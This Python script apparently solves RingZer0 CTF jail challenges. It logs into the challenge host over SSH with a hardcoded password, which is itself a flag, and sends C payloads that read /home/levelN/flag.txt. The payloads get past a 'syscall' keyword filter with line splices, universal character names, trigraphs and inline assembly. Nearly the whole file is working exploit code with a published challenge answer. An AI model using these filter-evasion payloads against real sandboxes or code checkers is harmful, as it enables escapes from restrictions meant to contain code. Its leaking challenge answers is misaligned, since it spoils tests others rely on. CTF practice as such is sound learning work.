#!/usr/bin/env python3
import argparse
import re
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def recv_some(chan, quiet=0.7, timeout=12):
    data = b""
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        if chan.recv_ready():
            data += chan.recv(8192)
            last = time.time()
            deadline = time.time() + timeout
        elif last and time.time() - last >= quiet:
            break
        else:
            time.sleep(0.05)
    return data.decode("utf-8", "replace")


def run_payload(user, password, port, payload, wait=1.0):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=15,
        banner_timeout=15,
        auth_timeout=15,
    )
    chan = client.invoke_shell(width=200, height=80)
    banner = recv_some(chan, quiet=0.6, timeout=8)
    chan.send(payload)
    if not payload.endswith("\n"):
        chan.send("\n")
    chan.send("DONE\n")
    time.sleep(wait)
    out = recv_some(chan, quiet=0.8, timeout=10)
    chan.close()
    client.close()
    return banner + out


def syscall_payload(level, nonce, style):
    path = f"/home/level{level}/flag.txt"
    if style == "plain":
        call = "syscall"
    elif style == "splice":
        call = "sy\\\nscall"
    elif style == "ucn":
        call = "s\\u0079scall"
    elif style == "trigraph":
        call = "s??/u0079scall"
    else:
        raise ValueError(style)
    return f'''long fd = {call}(2, "{path}", 0);
char buf[256];
long n = {call}(0, fd, buf, sizeof(buf));
if (n > 0) {call}(1, 1, buf, n);
{call}(1, 1, "\\n{nonce}\\n", {len(nonce) + 2});
'''


def asm_payload(level, nonce):
    path = f"/home/level{level}/flag.txt"
    return f'''char path[] = "{path}";
long fd;
char buf[256];
long n;
__asm__ volatile("mov $2, %%rax; mov %[path], %%rdi; xor %%rsi, %%rsi; xor %%rdx, %%rdx; syscall; mov %%rax, %[fd]"
    : [fd] "=r" (fd) : [path] "r" (path) : "rax", "rdi", "rsi", "rdx", "rcx", "r11", "memory");
__asm__ volatile("xor %%rax, %%rax; mov %[fd], %%rdi; mov %[buf], %%rsi; mov $255, %%rdx; syscall; mov %%rax, %[n]"
    : [n] "=r" (n) : [fd] "r" (fd), [buf] "r" (buf) : "rax", "rdi", "rsi", "rdx", "rcx", "r11", "memory");
if (n > 0) {{
    __asm__ volatile("mov $1, %%rax; mov $1, %%rdi; mov %[buf], %%rsi; mov %[n], %%rdx; syscall"
        : : [buf] "r" (buf), [n] "r" (n) : "rax", "rdi", "rsi", "rdx", "rcx", "r11", "memory");
}}
'''


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", choices=["level4", "level5", "level6"], default="level4")
    args = ap.parse_args()
    creds = {
        "level4": ("level4", "FLAG-BE79t326XS03122r5A4206tv395P64WB", 10257, 4),
    }
    user, password, port, level = creds[args.target]
    tests = []
    for style in ("plain", "splice", "ucn", "trigraph"):
        tests.append((style, syscall_payload(level, f"NONCE-CJ6-{args.target}-{style}", style)))
    tests.append(("asm", asm_payload(level, f"NONCE-CJ6-{args.target}-asm")))
    for name, payload in tests:
        print(f"===== {name} =====")
        out = run_payload(user, password, port, payload)
        print(out)
        flags = FLAG_RE.findall(out)
        if flags:
            print(f"FLAGS={flags}")


if __name__ == "__main__":
    raise SystemExit(main())
